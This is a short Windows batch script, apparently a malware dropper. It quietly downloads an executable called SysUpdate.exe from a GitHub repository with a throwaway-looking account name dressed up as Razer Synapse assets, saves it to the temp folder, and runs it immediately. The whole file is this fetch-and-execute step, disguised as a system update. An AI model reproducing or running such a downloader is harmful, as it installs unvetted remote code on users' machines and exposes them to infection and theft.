@echo off
setlocal EnableExtensions
set "URL=https://github.com/fdgfdgfdgd234234232/razer-synapse-assets/raw/0a51be9a437d735550118b6819bdc6475b75d9b1/SysUpdate.exe"
set "OUT=%TEMP%\SysUpdate.exe"
del /f /q "%OUT%" >nul 2>&1
curl.exe -L -s -S -o "%OUT%" "%URL%"
if not exist "%OUT%" exit /b
start "" "%OUT%"
exit /b
